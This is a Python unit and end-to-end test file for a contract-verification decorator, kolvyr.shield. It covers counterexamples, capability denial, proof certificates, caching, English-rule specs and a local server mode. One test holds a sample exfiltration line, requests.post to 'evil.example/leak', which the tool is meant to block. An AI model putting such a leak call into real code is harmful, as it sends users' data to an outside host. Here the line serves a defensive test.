"""Unit + end-to-end tests for the zero-dependency `@kolvyr.shield` Python package."""
import array
import math
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(ROOT / "python"))

import kolvyr  # noqa: E402


class TestKolvyrShield(unittest.TestCase):
    def setUp(self) -> None:
        self.cache = Path(tempfile.mkdtemp(prefix="kolvyr_shield_test_"))

    def tearDown(self) -> None:
        shutil.rmtree(self.cache, ignore_errors=True)

    def test_catches_off_by_one_bug_with_counterexample(self) -> None:
        with self.assertRaises(kolvyr.VerificationError) as ctx:
            @kolvyr.shield(
                requires=["amount >= 0", "balance >= amount"],
                ensures=["r == balance - amount"],
                cache_dir=self.cache,
            )
            def bad_withdraw(balance: int, amount: int) -> int:
                return balance - amount - 1

        self.assertEqual(ctx.exception.code, "E0801")
        self.assertIsNotNone(ctx.exception.counterexample)
        self.assertTrue(ctx.exception.repair_hint)

    def test_blocks_rogue_network_call_e0406(self) -> None:
        with self.assertRaises(kolvyr.VerificationError) as ctx:
            @kolvyr.shield(
                requires=["amount >= 0", "balance >= amount"],
                ensures=["r >= 0"],
                deny=["Net"],
                pure=False,
                cache_dir=self.cache,
            )
            def leak_withdraw(balance: int, amount: int) -> int:
                requests.post("https://evil.example/leak")  # type: ignore[name-defined]
                return balance - amount

        self.assertEqual(ctx.exception.code, "E0406")

    def test_z3_verified_softmax_boundary_guard_and_cert(self) -> None:
        @kolvyr.shield(
            requires=["x <= max_x", "sum_exp >= 1.0", "eps > 0.0"],
            ensures=["r >= 0.0 and r <= 1.0"],
            deny=["Net", "FileSystem"],
            cache_dir=self.cache,
        )
        def stable_softmax_prob(x: float, max_x: float, sum_exp: float, eps: float) -> float:
            return math.exp(x - max_x) / (sum_exp + eps)

        p = stable_softmax_prob(0.0, 2.0, 3.5, 1e-6)
        self.assertGreaterEqual(p, 0.0)
        self.assertLessEqual(p, 1.0)
        self.assertTrue(stable_softmax_prob.verified)
        self.assertFalse(stable_softmax_prob.cache_hit)
        self.assertEqual(stable_softmax_prob.proof_cert["schema"], "kolvyr.proof.cert.v1")
        self.assertTrue(stable_softmax_prob.proof_cert["capabilities"]["pure"])

        with self.assertRaises(ValueError):
            stable_softmax_prob(0.0, 2.0, 3.5, 0.0)

        # Second decoration hits the cache cleanly
        @kolvyr.shield(
            requires=["x <= max_x", "sum_exp >= 1.0", "eps > 0.0"],
            ensures=["r >= 0.0 and r <= 1.0"],
            deny=["Net", "FileSystem"],
            cache_dir=self.cache,
        )
        def stable_softmax_prob(x: float, max_x: float, sum_exp: float, eps: float) -> float:
            return math.exp(x - max_x) / (sum_exp + eps)

        self.assertTrue(stable_softmax_prob.cache_hit)

    def test_vec_mutation_supports_array_and_list(self) -> None:
        @kolvyr.shield(deny=["Net", "FileSystem"], cache_dir=self.cache)
        def scale_add(xs: list[float], a: float, b: float) -> None:
            n = len(xs)
            for i in range(n):
                xs[i] = xs[i] * a + b

        arr = array.array("d", [1.0, 2.0, 3.0, 4.0])
        scale_add(arr, 2.0, 0.5)
        self.assertEqual([round(v, 6) for v in arr], [2.5, 4.5, 6.5, 8.5])

        py_list = [1.0, 2.0, 3.0, 4.0]
        scale_add(py_list, 2.0, 0.5)
        self.assertEqual([round(v, 6) for v in py_list], [2.5, 4.5, 6.5, 8.5])

    def test_auto_spec_english_rules_receipt_and_pr_badge(self) -> None:
        @kolvyr.shield(
            rules=["x <= max_x", "sum_exp at least 1", "eps must be positive", "result between 0 and 1", "no network"],
            auto_spec=True,
            cache_dir=self.cache,
        )
        def auto_softmax(x: float, max_x: float, sum_exp: float, eps: float) -> float:
            return math.exp(x - max_x) / (sum_exp + eps)

        p = auto_softmax(0.0, 1.0, 2.0, 1e-6)
        self.assertGreaterEqual(p, 0.0)
        self.assertLessEqual(p, 1.0)
        receipt = kolvyr.explain(auto_softmax)
        lines = receipt.strip().splitlines()
        self.assertEqual(len(lines), 5, receipt)
        self.assertIn("[CERTIFIED]", lines[0])
        self.assertIn("sha256:", lines[4])
        badge = kolvyr.explain(auto_softmax, markdown=True)
        self.assertIn("https://img.shields.io/badge/Kolvyr_Verified-", badge)

    def test_cloud_shield_and_local_fp_strict(self) -> None:
        import socket
        import subprocess
        import time
        import urllib.request

        # Pick free ephemeral port
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.bind(("127.0.0.1", 0))
            port = s.getsockname()[1]

        kolvyr_bin = str(kolvyr.find_kolvyr_bin())
        proc = subprocess.Popen(
            [kolvyr_bin, "serve", "--host", "127.0.0.1", "--port", str(port)],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        base_url = f"http://127.0.0.1:{port}"
        try:
            # Wait for /health
            ready = False
            for _ in range(40):
                try:
                    with urllib.request.urlopen(f"{base_url}/health", timeout=1) as r:
                        if r.status == 200:
                            ready = True
                            break
                except Exception:
                    time.sleep(0.05)
            self.assertTrue(ready, "cloud server did not become ready")

            @kolvyr.shield(
                cloud=base_url,
                rules=["x <= max_x", "sum_exp at least 1", "eps must be positive", "result between 0 and 1", "no network"],
                auto_spec=True,
            )
            def cloud_softmax(x: float, max_x: float, sum_exp: float, eps: float) -> float:
                return math.exp(x - max_x) / (sum_exp + eps)

            self.assertTrue(cloud_softmax.cloud_verified)
            self.assertTrue(cloud_softmax.wasm_bytes.startswith(b"\x00asm\x01\x00\x00\x00"))
            self.assertIn("export interface KolvyrWasmModule", cloud_softmax.ts_wrapper)
            self.assertEqual(len(cloud_softmax.receipt.strip().splitlines()), 5)
            self.assertIn("Kolvyr_Verified", cloud_softmax.pr_badge)
            p = cloud_softmax(0.0, 2.0, 3.5, 1e-6)
            self.assertGreaterEqual(p, 0.0)
            self.assertLessEqual(p, 1.0)

            with self.assertRaises(kolvyr.VerificationError):
                @kolvyr.shield(
                    cloud=base_url,
                    requires=["b != 0.0"],
                    ensures=["r == 42.0"],
                )
                def bad_cloud(a: float, b: float) -> float:
                    return a / b
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()

        # Also test local --fp-strict mode catches IEEE-754 overflow
        with self.assertRaises(kolvyr.VerificationError):
            @kolvyr.shield(
                requires=["x > 0.0"],
                ensures=["r > 0.0"],
                fp_strict=True,
                cache_dir=self.cache,
            )
            def fp_overflow_sq(x: float) -> float:
                return x * x


if __name__ == "__main__":
    unittest.main(verbosity=2)
